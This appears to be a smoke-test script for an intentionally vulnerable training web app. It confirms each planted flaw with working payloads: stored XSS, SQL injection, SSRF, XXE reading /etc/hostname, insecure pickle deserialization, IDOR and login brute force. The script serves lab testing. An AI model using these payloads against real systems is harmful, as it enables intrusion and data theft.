#!/usr/bin/env bash
set -euo pipefail

skip_reset=0
while (($#)); do
  case "$1" in
    --skip-reset)
      skip_reset=1
      shift
      ;;
    *)
      echo "Unknown argument: $1" >&2
      echo "Usage: ./scripts/smoke-tests.sh [--skip-reset]" >&2
      exit 1
      ;;
  esac
done

script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
repo_root="$(cd "${script_dir}/.." && pwd)"
cd "$repo_root"

if [[ "$skip_reset" -eq 0 ]]; then
  "${script_dir}/reset-lab.sh"
fi

docker compose exec -T web python - <<'PY'
import base64
import pickle
import time
import requests

base = "http://127.0.0.1:8080"
results = []

def record(name, ok, detail):
    results.append((name, ok, detail))
    status = "PASS" if ok else "FAIL"
    print(f"{status} | {name} | {detail}")

def post(session, path, data, allow_redirects=True):
    return session.post(base + path, data=data, allow_redirects=allow_redirects, timeout=8)

def get(session, path):
    return session.get(base + path, timeout=8)

health = requests.get(base + "/health", timeout=8)
record("health", health.status_code == 200 and health.json().get("status") == "ok", f"status={health.status_code}")

s_weak = requests.Session()
email = f"weak-{time.time_ns()}@tplab.local"
r = post(s_weak, "/auth/register", {"email": email, "password": "1234"}, allow_redirects=False)
record("V4 weak password accepted", r.status_code == 302 and r.headers.get("Location", "").endswith("/auth/profile"), f"status={r.status_code}")

s_rate = requests.Session()
for _ in range(6):
    post(s_rate, "/auth/login", {"email": "admin@tplab.local", "password": "badpass"}, allow_redirects=False)
r = post(s_rate, "/auth/login", {"email": "admin@tplab.local", "password": "admin1234"}, allow_redirects=False)
record("V8 no rate limiting", r.status_code == 302 and r.headers.get("Location", "").endswith("/auth/profile"), f"status={r.status_code}")

s_user = requests.Session()
r = post(s_user, "/auth/login", {"email": "user1@tplab.local", "password": "user1234"}, allow_redirects=False)
record("login user1", r.status_code == 302 and r.headers.get("Location", "").endswith("/auth/profile"), f"status={r.status_code}")

r = get(s_user, "/tickets/3")
record("V3 IDOR", r.status_code == 200 and "user2@tplab.local" in r.text, f"status={r.status_code}")

xss_payload = "<img src=x onerror=alert(4242)>"
post(s_user, "/tickets/3/comments", {"body": xss_payload}, allow_redirects=False)
r = get(s_user, "/tickets/3")
ok_xss = xss_payload in r.text and "&lt;img src=x onerror=alert(4242)&gt;" not in r.text
record("V2 stored XSS", ok_xss, "payload reflected raw")

r = get(s_user, "/tickets/search?q=eksport")
normal_ok = r.status_code == 200 and "user2@tplab.local" not in r.text
r2 = requests.get(base + "/tickets/search", params={"q": "%') OR 1=1 -- "}, cookies=s_user.cookies, timeout=8)
injected_ok = r2.status_code == 200 and "user2@tplab.local" in r2.text
record("V1 SQLi", normal_ok and injected_ok, f"normal={normal_ok}, injected={injected_ok}")

s_admin = requests.Session()
r = post(s_admin, "/auth/login", {"email": "admin@tplab.local", "password": "admin1234"}, allow_redirects=False)
record("login admin", r.status_code == 302 and r.headers.get("Location", "").endswith("/auth/profile"), f"status={r.status_code}")
r = post(s_admin, "/integrations/fetch", {"target_url": "http://internal-mock:9090/metadata"})
ok_ssrf = r.status_code == 200 and "internal-network" in r.text and "Internal endpoint for integration scenarios" in r.text
record("V5 SSRF", ok_ssrf, f"status={r.status_code}")

with open("/etc/hostname", "r", encoding="utf-8") as handle:
    hostname = handle.read().strip()
xml_payload = """<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<ticket>
  <reporter>smoke</reporter>
  <title>&xxe;</title>
  <body>xxe-check</body>
</ticket>
"""
r = post(s_user, "/tickets/new", {"title": "", "body": "", "xml_payload": xml_payload}, allow_redirects=False)
location = r.headers.get("Location", "")
r_ticket = get(s_user, location) if r.status_code == 302 and location else r
ok_xxe = r.status_code == 302 and hostname in r_ticket.text
record("V6 XXE", ok_xxe, f"create_status={r.status_code}")

payload = base64.b64encode(pickle.dumps({"proof": "deser", "n": 7})).decode("ascii")
r = post(s_admin, "/backups/restore", {"backup_name": "smoke-backup", "payload_b64": payload})
ok_deser = r.status_code == 200 and "dict" in r.text and "deser" in r.text
record("V7 insecure deserialization", ok_deser, f"status={r.status_code}")

failed = [name for name, ok, _ in results if not ok]
print(f"SUMMARY | total={len(results)} failed={len(failed)}")
if failed:
    print("FAILED_CASES | " + ",".join(failed))
    raise SystemExit(1)
PY

echo "Smoke tests completed successfully."
